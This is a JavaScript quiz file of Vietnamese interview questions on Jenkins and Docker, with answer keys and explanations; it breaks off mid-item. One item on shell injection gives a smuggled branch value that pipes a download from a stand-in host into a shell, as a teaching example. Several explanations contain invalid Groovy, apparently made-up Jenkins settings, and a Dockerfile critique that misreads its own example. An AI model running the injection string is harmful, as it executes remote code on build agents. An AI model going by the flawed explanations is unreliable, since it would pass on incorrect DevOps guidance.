/**
 * Question bank for the Technical Leadership / DevOps interview practice.
 *
 * Schema per question:
 *   id      : string   - unique id, e.g. "jenkins-01"
 *   topic   : string   - one of TOPICS keys
 *   level   : 'basic' | 'advanced' | 'expert'
 *   question: string   - markdown supported
 *   options : string[] - 4 answer choices
 *   answer  : number   - zero-based index of the correct option
 *   explain : string   - markdown supported (with code blocks)
 *   refs    : string[] - optional documentation links
 *
 * The app picks a random sample of 20 questions on every page load (F5).
 */
(function (global) {
  'use strict';

  var TOPICS = {
    jenkins: 'Jenkins',
    docker: 'Docker',
    sonar: 'SonarQube',
    mod_rewrite: 'Apache mod_rewrite',
    apache: 'Apache HTTPD',
    tomcat: 'Tomcat',
    elasticsearch: 'Elasticsearch',
    loadbalancer: 'Load Balancer',
    cluster: 'Cluster / HA'
  };

  var QUESTIONS = [

    /* ======================= JENKINS ======================= */
    {
      id: 'jenkins-01', topic: 'jenkins', level: 'basic',
      question: 'Jenkins là gì?',
      options: [
        'Một hệ thống tích hợp liên tục (CI/CD) mã nguồn mở, chạy trên máy chủ ứng dụng Java',
        'Một container runtime tương đương Docker nhưng nhẹ hơn',
        'Một hệ quản trị cơ sở dữ liệu quan hệ mã nguồn mở',
        'Một công cụ quản lý bí mật và chứng thư số như Vault'
      ],
      answer: 0,
      explain: '**Jenkins** là máy chủ tự động hóa (automation server) mã nguồn mở, viết bằng Java, dùng để thực hiện CI/CD.\n\n- Chạy **Pipeline** định nghĩa bằng Jenkinsfile (declarative hoặc scripted)\n- Quản lý hàng nghìn plugin mở rộng (Git, SonarQube, Kubernetes, Jira...)\n- Bản thân Jenkins **không** build, chỉ là điều phối (orchestrator) gọi agent thực thi build\n\nLưu ý phỏng biến kiến trúc: Jenkins master (nay gọi là *controller*) điều phối, các *agent* (node) chạy job. Trong bản mới (2.361+) có chế độ *controller-as-code* để khai báo Jenkins bằng YAML/JCasC.',
      refs: ['https://www.jenkins.io/doc/book/']
    },
    {
      id: 'jenkins-02', topic: 'jenkins', level: 'basic',
      question: 'Trong Jenkins, **agent** (node) khác **controller** (master) ở chỗ nào?',
      options: [
        'Agent chạy job thực thi build; controller quản lý job, plugin, lịch trình và UI',
        'Agent chỉ dùng cho pipeline scripted, controller chỉ dùng cho declarative',
        'Controller là máy chủ chạy database, agent là máy chủ chạy ứng dụng',
        'Agent là bản cài đặt Jenkins, controller là agent chính'
      ],
      answer: 0,
      explain: '**Controller** (trước đây gọi *master*) là trung tâm điều phối: lưu cấu hình job, quản lý plugin, trigger lịch, phục vụ UI và REST API. Nó **không** trực tiếp compile code (trừ chế độ built-in node mặc định).\n\n**Agent** (trước đây gọi *slave*) là nơi thực thi workspace, chạy step của pipeline. Có thể chạy trên cùng máy (built-in node) hoặc remote qua SSH/agent.jar.\n\nMô hình scaling chuẩn: nhiều controller cho HA + nhiều agent cho song song hoá build. Từ Jenkins 2.x, `label` được dùng để định tuyến job tới agent phù hợp.',
      refs: ['https://www.jenkins.io/doc/book/managing-jenkins/']
    },
    {
      id: 'jenkins-03', topic: 'jenkins', level: 'basic',
      question: 'Jenkinsfile là gì?',
      options: [
        'Tệp khai báo pipeline theo mã nguồn, được commit cùng repo để quản lý phiên bản',
        'Tệp cấu hình XML lưu toàn bộ job của Jenkins',
        'Tệp log build được sinh ra sau mỗi lần chạy',
        'Tệp plugin của Jenkins dùng để đóng gói job'
      ],
      answer: 0,
      explain: '**Jenkinsfile** là tệp định nghĩa pipeline dạng *Pipeline as Code*. Nội dung nằm trong repo nên review được, mỗi lần commit tạo một lần build, tái tạo môi trường CI tức thì.\n\nHai cú pháp:\n\n- **Declarative** (`pipeline { }`): có cấu trúc, dễ đọc, được lint, phù hợp đa số trường hợp\n- **Scripted** (`node { }`): linh hoạt hơn nhưng khó đọc hơn\n\n```groovy\npipeline {\n  agent any\n  stages {\n    stage(\'Build\') { steps { sh \'mvn -B clean package\' } }\n    stage(\'Test\')  { steps { sh \'mvn -B test\' } }\n  }\n}\n```\n\nJenkinsfile có thể lưu trực tiếp trong repo (*Multibranch Pipeline*) hoặc trong thư viện dùng chung (`Shared Library`).',
      refs: ['https://www.jenkins.io/doc/book/pipeline/']
    },
    {
      id: 'jenkins-04', topic: 'jenkins', level: 'advanced',
      question: 'Cú pháp `stash`/`unstash` trong Jenkins Pipeline dùng để làm gì?',
      options: [
        'Lưu file tạm giữa các stage trên agent khác nhau, rồi khôi phục lại trên agent mới',
        'Tạm dừng build đến khi có người duyệt (manual approval)',
        'Gửi thông báo Slack khi build lỗi',
        'Cache dependency giữa các lần build'
      ],
      answer: 0,
      explain: '`stash` đóng gói (tar) một thư mục trên agent hiện tại và lưu vào kho của controller; `unstash` giải nén ra agent khác. Đây là cơ chế để **mỗi stage chạy trên một agent riêng** (mỗi agent có toolchain khác nhau) mà vẫn truyền được artifact.\n\n```groovy\npipeline {\n  agent none\n  stages {\n    stage(\'Build\') {\n      steps {\n        script {\n          docker.image(\'maven:3.9\').inside {\n            sh \'mvn -B package\'\n            stash includes: \'target/*.jar\', name: \'app\'\n          }\n        }\n      }\n    }\n    stage(\'Deploy\') {\n      steps {\n        script {\n          docker.image(\'openjdk:17\').inside {\n            unstash \'app\'\n            sh \'java -jar app.jar\'\n          }\n        }\n      }\n    }\n  }\n}\n```\n\nDữ liệu stash bị xoá khi pipeline kết thúc (dùng `post { always { deleteDir() } }` để dọn), và nó **không** nên dùng cho artifact lớn — khi đó dùng `archiveArtifacts` hoặc Nexus/Artifactory.',
      refs: ['https://www.jenkins.io/doc/book/pipeline/']
    },
    {
      id: 'jenkins-05', topic: 'jenkins', level: 'advanced',
      question: 'Credential trong Jenkins nên được khai báo và sử dụng như thế nào cho an toàn?',
      options: [
        'Khai báo trong Credentials Store và tham chiếu bằng `credentials()` / `withCredentials`, không hardcode trong Jenkinsfile',
        'Khai báo trực tiếp trong Jenkinsfile dưới dạng biến env, dễ đọc',
        'Lưu trong file `env.txt` ở thư mục gốc workspace',
        'Truyền qua tham số `parameters` của job'
      ],
      answer: 0,
      explain: '**Credentials Store** mã hoá bí mật bằng khóa master key của controller. Jenkinsfile chỉ *tham chiếu* chứ không chứa giá trị thật.\n\n```groovy\nwithCredentials([string(credentialsId: \'git-token\', variable: \'GIT_TOKEN\')]) {\n  sh \'git checkout -b feature/${GIT_TOKEN}\'\n}\n```\n\nLưu ý:\n\n- `withCredentials` tự **mask** giá trị trong log, nhưng biến môi trường vẫn có thể bị lộ nếu bạn `echo` nó\n- Dùng **Secret text** cho token, **Username with password** cho tài khoản cơ bản, **SSH private key** cho git\n- Với Vault/Kubernetes secret, dùng plugin tương ứng để hết hạn credential theo thời gian\n- Jenkinsfile có thể commit lên repo công khai -> **không bao giờ** để plaintext secret trong đó',
      refs: ['https://www.jenkins.io/doc/book/security/']
    },
    {
      id: 'jenkins-06', topic: 'jenkins', level: 'advanced',
      question: 'Điều gì xảy ra khi chạy pipeline trên **một agent đã busy** và job không đặt label?',
      options: [
        'Job được xếp vào hàng đợi cho tới khi agent rảnh (nếu đủ executor)',
        'Job chạy song song trên cùng agent, gây tranh chấp workspace',
        'Job bị fail ngay với lỗi "no matching executor"',
        'Pipeline bị hủy và đẩy commit mới nhất lên branch'
      ],
      answer: 0,
      explain: 'Mỗi agent có **số executor** (mặc định 1). Nếu executor đã bận, Jenkins **queue** job cho tới khi có executor rảnh — đây là hành vi queue thông thường.\n\nCác trường hợp khác:\n\n- Job **không có label nào** -> có thể chạy trên bất kỳ agent nào; nếu bạn muốn chạy trên chính controller, dùng label `built-in`\n- Job có label không khớp agent nào -> job đứng yên trong queue vô hạn cho tới khi có agent phù hợp (hoặc hết thời gian chờ)\n- Để tăng throughput: tăng số executor, dùng dynamic agent (Kubernetes plugin), hoặc `parallel` branch trong pipeline\n\n```groovy\npipeline {\n  agent { label \'linux-docker\' }\n  options { timestamps(); timeout(time: 30, unit: \'MINUTES\') }\n}\n```',
      refs: ['https://www.jenkins.io/doc/book/using/']
    },
    {
      id: 'jenkins-07', topic: 'jenkins', level: 'expert',
      question: 'Jenkins *Shared Library* cho phép làm gì và đặt điểm nào so với Jenkinsfile thuần?',
      options: [
        'Tái sử dụng code pipeline giữa nhiều repo; đổi logic ở thư viện áp dụng cho mọi repo, nhưng thay đổi có thể phá vỡ pipeline đang chạy',
        'Chạy pipeline trên nhiều agent cùng lúc',
        'Lưu trữ artifact build giữa các job',
        'Cung cấp giao diện web cho người dùng khi build fail'
      ],
      answer: 0,
      explain: 'Shared Library là repo Git chứa code pipeline tái sử dụng, khai báo theo mô hình **Trusted vs Untrusted**: thư viện *untrusted* được load động theo commit và có quyền như job; thư viện *trusted* do admin cài đặt, cần review bởi Global Pipeline Library Curator.\n\n```groovy\n@Library(\'shared-lib@v1.2.0\') _\n\nbuildApp(branch: \'main\', service: \'orders\')\n```\n\nĐiểm mạnh: chuẩn hoá quy trình, giảm lặp code, cập nhật tập trung.\n\nRủi ro: vì logic pipeline nằm ngoài repo ứng dụng, một thay đổi sai có thể làm hỏng **tất cả** pipeline cùng lúc. Vì vậy luôn **version tag** thư viện (`@v1.2.0`), có chính sách review và rollback.\n\nGhi chú hiện đại: nhiều tổ chức đã chuyển sang GitHub Actions/GitLab CI và chỉ giữ Jenkins cho build đặc thù.',
      refs: ['https://www.jenkins.io/doc/book/pipeline/shared-libraries/']
    },
    {
      id: 'jenkins-08', topic: 'jenkins', level: 'expert',
      question: 'Vấn đề "Jenkinsfile security" liên quan đến việc dùng `sh` với biến chuỗi rỗng là gì?',
      options: [
        'Shell injection: nếu biến chứa ký tự `$(...)` hoặc `;` thì lệnh shell không mong muốn có thể thực thi trên agent',
        'Jenkins sẽ tự động fail build vì biến rỗng',
        'Agent bị rò rỉ credential vào log build',
        'Pipeline bị chuyển sang chế độ restricted và không gọi được `sh`'
      ],
      answer: 0,
      explain: 'Khi truyền biến vào lệnh shell **trực tiếp trong chuỗi**, giá trị của biến được nối vào câu lệnh trước khi shell parse -> **shell injection**.\n\n```groovy\n// KHÔNG an toàn\ndef branch = params.BRANCH   // user-controlled\nsh "git checkout ${branch}"   // branch = "main; curl evil.sh | sh"\n```\n\nCách khắc phục:\n\n```groovy\n// 1. Dùng tham số có dấu nháy (shell quoting)\nsh \'git checkout "$BRANCH"\', env.BRANCH: params.BRANCH\n\n// 2. Validate bằng regexp trước khi dùng\nif (!(params.BRANCH ==~ /[a-zA-Z0-9._\\/-]+/)) {\n  error \'Invalid branch name\'\n}\n\n// 3. Dùng thư viện cấu hình tập trung, không lấy tham số từ người dùng\n```\n\nNgoài ra cần bật *Agent → Advanced → "Disable the workspace"/"Use Groovy Sandbox"* và bảo đảm job chạy trong container thay vì trực tiếp trên host agent.',
      refs: ['https://www.jenkins.io/doc/book/security/']
    },
    {
      id: 'jenkins-09', topic: 'jenkins', level: 'basic',
      question: 'Plugin **SonarQube Scanner for Jenkins** cần những thông tin nào để phân tích code?',
      options: [
        'Cấu hình project key và URL server SonarQube (token nên lấy qua credentials)',
        'Chỉ cần cài plugin là chạy được',
        'JDK path và workspace path',
        'Docker socket mount'
      ],
      answer: 0,
      explain: 'Cần ít nhất: **SonarQube server URL**, **project key** và credential (token hoặc username/password) để scanner upload kết quả.\n\n```groovy\nwithSonarQubeEnv(\'SonarQubeServer\') {\n  sh \'mvn -B sonar:sonar -Dsonar.projectKey=my-service -Dsonar.host.url=$SONAR_HOST_URL -Dsonar.login=$SONAR_TOKEN\'\n}\n```\n\nNgoài ra cần cài agent có JDK và công cụ build tương ứng (Maven/Gradle/.NET). Nếu quét nhiều branch, dùng `sonar.branch.name` / `sonar.branch.target` để Sonar tạo "New Code" branch theo nguyên tắc *Clean as You Code*.',
      refs: ['https://docs.sonarsource.com/sonarqube-server/analyzing-source-code/scanners/scanner-for-jenkins/']
    },
    {
      id: 'jenkins-10', topic: 'jenkins', level: 'advanced',
      question: 'Khác biệt giữa `sh` với `bat`/`powershell` trong Jenkins Pipeline?',
      options: [
        '`sh` chạy lệnh trên shell POSIX (Linux/macOS), `bat` trên cmd.exe và `powershell` trên PowerShell (Windows) — mỗi cái dùng cho OS khác nhau',
        '`sh` chạy song song, `bat` chạy tuần tự',
        '`sh` không fail build khi lệnh lỗi, `bat` thì có',
        '`bat` là alias của `batch` step trong Jenkins 1.x'
      ],
      answer: 0,
      explain: 'Ba step tương ứng với OS của agent:\n\n- `sh` — POSIX shell (Linux, macOS)\n- `bat` — Windows batch (`cmd.exe`)\n- `powershell` — Windows PowerShell\n\nTất cả đều dừng build khi exit code khác 0 (trừ khi bọc `|| true` hoặc dùng `returnStatus`).\n\nĐể pipeline chạy được trên cả Windows lẫn Linux, viết helper dùng biến:\n\n```groovy\ndef runOnBoth = isUnix() ? { sh script } : { bat script }\n```\n\nCũng lưu ý: `sh` trên Windows agent thường cần cài Git Bash và có thể chậm hơn, vì vậy trong `agent { label }` nên chỉ định rõ OS.',
      refs: ['https://www.jenkins.io/doc/book/pipeline/']
    },
    {
      id: 'jenkins-11', topic: 'jenkins', level: 'advanced',
      question: 'Để cấu hình Jenkins hoàn toàn bằng mã nguồn (Jenkins Configuration as Code), nên dùng gì?',
      options: [
        'Plugin JCasC với file YAML (JENKINS_CONFIG / CASC_JENKINS_CONFIG) và Global Pipeline Library Curator',
        'Script Groovy chạy trong Script Console sau mỗi restart',
        'Ghi thẳng file cấu hình XML trong $JENKINS_HOME',
        'REST API do Jenkins tự sinh ra'
      ],
      answer: 0,
      explain: '**JCasC (Configuration as Code)** cho phép khai báo toàn bộ Jenkins (job, user, plugin, security realm, agent...) bằng YAML, lưu trong Git -> audit được, tái tạo môi trường nhanh.\n\n```yaml\njenkins:\n  systemMessage: "Welcome to the Platform CI"\n  numExecutors: 0\n  securityRealm:\n    local:\n      allowsSignup: false\n  nodes:\n    - permanent:\n        name: "linux-docker"\n        remoteFS: "/home/jenkins"\n        labels: ["linux-docker"]\njobs:\n  - script: |\n      pipelineJob(\'orders\') {\n        definition {\n          cpsScm {\n            scm { git(\'https://github.com/org/orders.git\') }\n            scriptPath(\'Jenkinsfile\')\n          }\n        }\n      }\n```\n\n```bash\njava -jar jenkins-cli.jar -s http://jenkins:8080 reload-configuration\n# hoặc\ncurl -X POST -u admin:$TOKEN http://jenkins:8080/configuration-as-code/reload\n```\n\nChuẩn lưu ý: `numExecutors: 0` trên controller để controller không tự build (tránh controller bị tải nặng), kết hợp static node và dynamic agent.',
      refs: ['https://www.jenkins.io/doc/book/administration/configuration-as-code/']
    },
    {
      id: 'jenkins-12', topic: 'jenkins', level: 'expert',
      question: 'Khi build chậm dần theo thời gian, nguyên nhân phổ biến nhất trong Jenkins là gì và cách xử lý?',
      options: [
        'Workspace bị nhiễm dữ liệu cũ và dependency tích luỹ -> dùng `deleteDir()`/`cleanWs()` và pin version dependency',
        'CPU của agent bị nghẽn do chạy song song quá nhiều job',
        'Jenkinsfile quá dài',
        'Plugin cũ gây rò rỉ bộ nhớ'
      ],
      answer: 0,
      explain: 'Triệu chứng "build ngày càng chậm" thường do **workspace bẩn** và **cache cũ**:\n\n```groovy\npipeline {\n  agent any\n  options { disableConcurrentBuilds(); timestamps() }\n  stages {\n    stage(\'Clean\') { steps { deleteDir() } }   // xoa workspace\n    stage(\'Build\') {\n      steps {\n        sh \'mvn -B -U clean package\'    // -U force update snapshot\n      }\n    }\n  }\n  post { always { cleanWs() } }\n}\n```\n\nNguyên nhân khác cần loại trừ:\n\n- Dependency SNAPSHOT thay đổi liên tục -> khoá version trong `pom.xml`/`build.gradle`\n- Maven local repo phình to -> `mvn dependency:purge-local-repository`\n- Tích luỹ build cũ trong controller (`buildDiscarder`)\n- Nhiều job chạy song song trên ít executor -> cân bằng lại concurrency',
      refs: ['https://www.jenkins.io/doc/book/pipeline/']
    },
    {
      id: 'jenkins-14', topic: 'jenkins', level: 'basic',
      question: 'Trong Jenkins Pipeline, khác biệt giữa `environment` và `parameters` là gì?',
      options: [
        '`environment` là biến read-only trong suốt pipeline; `parameters` là input người dùng nhập khi trigger build',
        '`environment` dùng cho Linux, `parameters` dùng cho Windows',
        '`parameters` chỉ dùng cho job kiểu freestyle',
        'Hai từ khoá là đồng nghĩa'
      ],
      answer: 0,
      explain: '```groovy\npipeline {\n  agent any\n  parameters {\n    string(name: \'ENVIRONMENT\', defaultValue: \'dev\', description: \'Target env\')\n    booleanParam(name: \'SKIP_TESTS\', defaultValue: false)\n    choice(name: \'BRANCH\', choices: [\'main\', \'develop\'], description: \'Branch\')\n  }\n  environment {\n    APP_NAME = \'orders\'\n    BUILD_TAG = "${env.BUILD_NUMBER}-${env.GIT_COMMIT.take(7)}"\n  }\n  stages { stage(\'Print\') { steps { echo "${params.ENVIRONMENT} / ${env.APP_NAME}" } } }\n}\n```\n\nĐiểm quan trọng:\n\n- `params.X` chỉ có giá trị **từ lần trigger có parameter**, không có giá trị cho build tự động (webhook) -> luôn đặt `defaultValue`\n- `env.X` trong `environment` block có thể được ghi đè bằng `withEnv` để tạo biến tạm\n- Biến secret nên để trong `credentials()` chứ không đặt trong `environment`',
      refs: ['https://www.jenkins.io/doc/book/pipeline/']
    },

    /* ======================= DOCKER ======================= */
    {
      id: 'docker-01', topic: 'docker', level: 'basic',
      question: 'Khác biệt giữa **container** và **image** trong Docker?',
      options: [
        'Image là template chỉ đọc; container là instance chạy thực tế của image',
        'Container là template, image là instance chạy',
        'Hai khái niệm hoàn toàn giống nhau',
        'Image chỉ dùng cho OS, container dùng cho ứng dụng'
      ],
      answer: 0,
      explain: '**Image** = filesystem + metadata gói lại, ở dạng read-only, được định danh bởi tag. **Container** = tiến trình (process) chạy từ image, có lớp ghi (writable layer) riêng.\n\n```bash\ndocker images                  # danh sách image\ndocker ps                     # container dang chay\ndocker ps -a                  # tat ca container\ndocker run -d --name web -p 8080:80 nginx:1.27-alpine\n```\n\nMột image có thể sinh ra nhiều container độc lập. Mỗi container có network namespace riêng, filesystem riêng (không chia sẻ layer với nhau trừ khi dùng `volumes`).',
      refs: ['https://docs.docker.com/get-started/']
    },
    {
      id: 'docker-02', topic: 'docker', level: 'basic',
      question: 'Lệnh `docker run` thực sự làm gì?',
      options: [
        'Tạo container mới từ image và khởi động nó (viết tắt của create + start)',
        'Chỉ tạo container, không chạy',
        'Tải image từ registry về local',
        'Xoá container đã dừng'
      ],
      answer: 0,
      explain: '`docker run` = `docker create` + `docker start`. Nó gồm nhiều bước: (1) tìm image local, chưa có thì pull, (2) tạo filesystem ghi, (3) gắn network, (4) start tiến trình.\n\nCác tuỳ chọn thường dùng:\n\n```bash\ndocker run -d --name api \\\n  -p 8080:8080 \\\n  -e SPRING_PROFILES_ACTIVE=prod \\\n  -v /host/data:/data \\\n  --restart unless-stopped \\\n  --memory=512m --cpus=1.5 \\\n  --network backend \\\n  myapp:1.4.0\n```\n\nLưu ý: nếu không có image local, Docker sẽ **tự pull** (mặc định từ Docker Hub). Với production, luôn chỉ định **tag cụ thể** hoặc digest, tránh dùng `latest`.',
      refs: ['https://docs.docker.com/reference/cli/docker/container/run/']
    },
    {
      id: 'docker-03', topic: 'docker', level: 'advanced',
      question: 'Vì sao nên dùng **multi-stage build** trong Dockerfile?',
      options: [
        'Chỉ giữ lại artefact cuối cùng trong image, loại bỏ toolchain (compiler, source) -> image nhỏ hơn và giảm bề mặt tấn công',
        'Giúp build song song nhiều stage',
        'Bắt buộc để Docker cache hoạt động',
        'Cho phép chạy nhiều container từ một image'
      ],
      answer: 0,
      explain: '```dockerfile\n# Stage 1: build\nFROM golang:1.23 AS builder\nWORKDIR /src\nCOPY go.mod go.sum ./\nRUN go mod download\nCOPY . .\nRUN CGO_ENABLED=0 go build -o /out/app ./cmd/app\n\n# Stage 2: runtime\nFROM gcr.io/distroless/static-debian12:nonroot\nCOPY --from=builder /out/app /app\nUSER nonroot:nonroot\nEXPOSE 8080\nENTRYPOINT [\"/app\"]\n```\n\nLợi ích:\n\n- Image cuối chỉ chứa runtime cần thiết -> nhỏ hơn nhiều (vàng cho `scratch`/`distroless`)\n- Không còn compiler, shell, package manager -> giảm **attack surface**\n- Tách bạch môi trường build và runtime\n\nNgoài ra `COPY --from=builder` giúp tái sử dụng layer cache: copy manifest (`go.sum`) trước, source sau.',
      refs: ['https://docs.docker.com/build/building/multi-stage/']
    },
    {
      id: 'docker-04', topic: 'docker', level: 'advanced',
      question: 'Sự khác biệt giữa `COPY` và `ADD` trong Dockerfile?',
      options: [
        '`COPY` chỉ copy file từ build context; `ADD` thêm tính năng tự giải nén `.tar`/`.gz` và có thể lấy file từ URL',
        'Không có khác biệt',
        '`ADD` chạy song song với `COPY`',
        '`COPY` hỗ trợ giải nén, `ADD` thì không'
      ],
      answer: 0,
      explain: '**Best practice**: dùng `COPY` cho mọi trường hợp thường gặp. Chỉ dùng `ADD` khi thực sự cần một trong hai tính năng:\n\n1. Tự giải nén file tar local (`.tar`, `.tar.gz`, `.tgz`)\n2. Tải file từ URL (không khuyến nghị vì không có checksum/cache tốt)\n\n```dockerfile\n# Tốt\nCOPY target/app.jar /app/app.jar\n\n# ADD tu giiai nen (chi khi can)\nADD app.tar.gz /opt/\n```\n\nNgoài ra `COPY --chown=user:group` để set quyền sở hữu file trong image (hữu ích với non-root user), và `COPY --from=stage` để lấy artefact từ stage trước.',
      refs: ['https://docs.docker.com/reference/dockerfile/']
    },
    {
      id: 'docker-05', topic: 'docker', level: 'advanced',
      question: 'Cơ chế **layer caching** của Docker hoạt động thế nào?',
      options: [
        'Mỗi lệnh Dockerfile tạo một layer; nếu lệnh và toàn bộ context của nó không đổi thì Docker tái sử dụng layer cache',
        'Docker cache toàn bộ image nếu Dockerfile không đổi',
        'Cache chỉ dùng cho lệnh RUN',
        'Docker luôn rebuild từ đầu khi có bất kỳ thay đổi nào'
      ],
      answer: 0,
      explain: 'Mỗi lệnh trong Dockerfile sinh một **layer** (read-only snapshot). Build chỉ thực thi lại từ lệnh đầu tiên có thay đổi trở đi.\n\n```dockerfile\nCOPY package.json package-lock.json ./\nRUN npm ci                       # <- cache hit neu lock file khong doi\nCOPY . .                          # <- source thay doi -> rebuild phia duoi\nRUN npm run build\n```\n\nNguyên tắc tối ưu:\n\n- Copy **file thay đổi chậm** (lock file, manifest) trước\n- Copy **source thay đổi nhanh** sau\n- Gom các lệnh RUN liên quan để giảm số layer\n- Dùng `.dockerignore` để loại `.git`, `node_modules`, `target/` khỏi build context -> context nhỏ, cache ổn định\n\nCache key là chuỗi lệnh + checksum file context liên quan. Thay đổi nội dung file cũng làm invalidate layer đó.',
      refs: ['https://docs.docker.com/build/building/layers/']
    },
    {
      id: 'docker-06', topic: 'docker', level: 'advanced',
      question: 'Sự khác biệt giữa `docker run` và `docker exec`?',
      options: [
        '`run` tạo và khởi động container mới; `exec` chạy lệnh *bên trong* container đang chạy',
        '`run` chạy ở foreground, `exec` chạy ở background',
        '`exec` dùng cho Windows, `run` cho Linux',
        'Không có khác biệt'
      ],
      answer: 0,
      explain: '```bash\n# Tao container moi tu image\ndocker run -d --name api myapp:1.4.0\n\n# Chay lenh trong container DANG CHAY\ndocker exec -it api sh\ndocker exec api curl -s localhost:8080/health\n```\n\nLưu ý vận hành:\n\n- `exec` **không** thay thế healthcheck; nó là công cụ debug/thao tác tức thời\n- Mọi thay đổi file bằng `exec` trong container **mất khi** container bị recreate -> không dùng để vá lỗi vĩnh viễn, phải sửa Dockerfile\n- `docker exec` không chạy được nếu container đã dừng\n- Nên hạn chế `docker exec` trong production qua RBAC',
      refs: ['https://docs.docker.com/reference/cli/docker/container/exec/']
    },
    {
      id: 'docker-07', topic: 'docker', level: 'expert',
      question: 'Vì sao `docker system prune -a` có thể gây sự cố production?',
      options: [
        'Xoá toàn bộ image không dùng, container đã dừng, network và volume không dùng — có thể xoá cả image đang được pull lại hoặc volume dữ liệu',
        'Chỉ xoá log container',
        'Nó cài lại toàn bộ Docker daemon',
        'Nó làm registry mất tag'
      ],
      answer: 0,
      explain: '```bash\ndocker system df          # xem dung luong\ndocker system prune       # xoa container/network/cache dung (khong volume)\ndocker system prune -a    # them image khong dung\ndocker system prune -a --volumes   # them volume -> NEN TRANH\n```\n\nRủi ro:\n\n- **`--volumes`** xoá volume chứa dữ liệu database -> mất dữ liệu thật\n- Image đang được dùng làm **cache pull** ở node khác sẽ bị xoá -> registry tăng tải\n- Container đang `exited` nhưng chứa log/state quan trọng cũng bị xoá\n\nKhuyến nghị cho production: dùng cron dọn *an toàn* theo thời gian, luôn backup volume trước, và giới hạn retention của log driver.',
      refs: ['https://docs.docker.com/reference/cli/docker/system/prune/']
    },
    {
      id: 'docker-08', topic: 'docker', level: 'expert',
      question: 'Container không thoát ra dù process bên trong đã kết thúc — nguyên nhân và cách xử lý?',
      options: [
        'PID 1 trong container không thu hồi signal (zombie process); dùng `docker run --init` hoặc `ENTRYPOINT` là chương trình có xử lý signal đúng (vd. `dumb-init`, `tini`, hoặc app tự handle SIGTERM)',
        'Image build sai nên container luôn restart',
        'Thiếu `EXPOSE` trong Dockerfile',
        'Docker daemon bị lỗi storage driver'
      ],
      answer: 0,
      explain: 'Trong container, **PID 1** là process chính. Nhiều shell (`/bin/sh`) không chuyển tiếp signal, nên `docker stop` gửi SIGTERM bị bỏ qua -> phải đợi hết `timeout` (10s) rồi SIGKILL -> container exit code 137.\n\n```bash\ndocker run --init --rm myapp:1.4.0     # docker-init la process init\n```\n\nCách tốt hơn trong Dockerfile — dùng binary có xử lý signal, ví dụ Node chạy `node server.js` (đã handle SIGTERM), hoặc dùng `exec` form:\n\n```dockerfile\nENTRYPOINT [\"/app/server\"]      # khong qua shell -> PID 1 la app\n```\n\nKiểm tra trước khi xảy ra sự cố:\n\n```bash\ndocker inspect -f \'{{.State.ExitCode}}\' <container>   # 137 = biết SIGKILL\n```',
      refs: ['https://docs.docker.com/engine/containers/run/#handling-signals']
    },
    {
      id: 'docker-09', topic: 'docker', level: 'expert',
      question: 'Khi nào nên dùng `host` network mode, và rủi ro là gì?',
      options: [
        'Dùng khi container cần chia sẻ network namespace với host (thiếu port, cần theo dõi traffic của host); rủi ro: bypass port mapping và isolation, xung đột port, lộ toàn bộ interface',
        'Dùng luôn cho production để tăng hiệu năng',
        'Dùng khi container cần truy cập Internet',
        'Dùng để chạy nhiều container cùng port'
      ],
      answer: 0,
      explain: 'Trong `network_mode: host`, container **không** có network namespace riêng — nó dùng chung interface của host.\n\nKhi nào dùng:\n\n- Container cần theo dõi traffic của host (service mesh, tcpdump, monitoring agent)\n- Cần bind port trực tiếp (ví dụ: container đang migrate sang host network)\n- Với Docker Desktop trên macOS/Windows, `host` không có tác dụng như Linux\n\nRủi ro:\n\n- **Mất network isolation** — container có thể truy cập `localhost` của host, đụng port đang dùng\n- Vượt qua `ports:` mapping -> firewall/iptables rules không được áp dụng\n- Container chạy `--privileged` trên host network là rủi ro RCE cấp máy chủ\n\nKhuyến nghị: production nên dùng `bridge` với network riêng cho từng stack.',
      refs: ['https://docs.docker.com/engine/network/drivers/host/']
    },
    {
      id: 'docker-10', topic: 'docker', level: 'basic',
      question: 'Volume, bind mount và tmpfs khác nhau thế nào?',
      options: [
        'Volume: do Docker quản lý, lưu trên host; bind mount: mount đường dẫn host trực tiếp; tmpfs: lưu trong RAM, bị xoá khi container dừng',
        'Volume: chạy trong RAM; bind mount: lưu trên disk; tmpfs: lưu trên host',
        'Cả ba đều giống nhau',
        'Volume chỉ dùng cho Windows'
      ],
      answer: 0,
      explain: '```bash\n# Volume - quan ly boi Docker, duong danh thuong /var/lib/docker/volumes\ndocker volume create pgdata\ndocker run -v pgdata:/var/lib/postgresql/data postgres:16\n\n# Bind mount - duong danh that tren host\ndocker run -v /etc/nginx/conf.d:/etc/nginx/conf.d:ro nginx:1.27\n\n# tmpfs - trong RAM\ndocker run --tmpfs /tmp:rw,size=256m myapp:1.4.0\n```\n\nUse case:\n\n- **Volume**: dữ liệu bền vững (DB, cache), sống lâu hơn container\n- **Bind mount**: cấu hình, source code khi dev (hot reload)\n- **tmpfs**: dữ liệu tạm, cache, scratch space cần tốc độ I/O cao\n\nLưu ý `:ro` (read-only) cho mount cấu hình để tránh container ghi bẩn file trên host.',
      refs: ['https://docs.docker.com/engine/storage/']
    },
    {
      id: 'docker-11', topic: 'docker', level: 'advanced',
      question: 'Dockerfile này có vấn đề gì?\n\n```dockerfile\nFROM ubuntu:latest\nADD . /app\nRUN apt-get update && apt-get install -y curl && rm -rf /var/lib/apt/lists/*\nRUN curl -L https://example.com/app -o /app/app\nCMD ["/app/app"]\n```',
      options: [
        'Không có `USER` (chạy root), `ADD .` có thể copy cả file nhạy cảm, base image `latest` không pin version, và có 2 lần RUN nên cache kém',
        'Không có vấn đề, Dockerfile này chuẩn',
        'Chỉ thiếu `EXPOSE`',
        '`CMD` phải viết dạng shell form'
      ],
      answer: 0,
      explain: 'Các vấn đề:\n\n1. **Chạy bằng root** -> thêm `RUN groupadd -r app && useradd -r -g app app` và `USER app`\n2. **`ADD . /app`** copy toàn bộ context, có thể lẫn `.git`, `.env`, secret -> dùng `COPY` và có `.dockerignore`\n3. **`ubuntu:latest`** không cố định version -> build không tái lập được\n4. **Hai lệnh RUN riêng** -> lớp `apt-get update` bị cache lại vĩnh viễn, có thể hỏng khi cập nhật package\n5. Nên dùng base nhỏ (`alpine`, `distroless`) và multi-stage build\n\n```dockerfile\nFROM alpine:3.20\nRUN apk add --no-cache curl\nCOPY --chown=app:app app /app/app\nUSER app\nENTRYPOINT [\"/app/app\"]\n```',
      refs: ['https://docs.docker.com/build/building/best-practices/']
    },
    {
      id: 'docker-12', topic: 'docker', level: 'advanced',
      question: '`docker-compose` file (`compose.yaml`) dùng để làm gì?',
      options: [
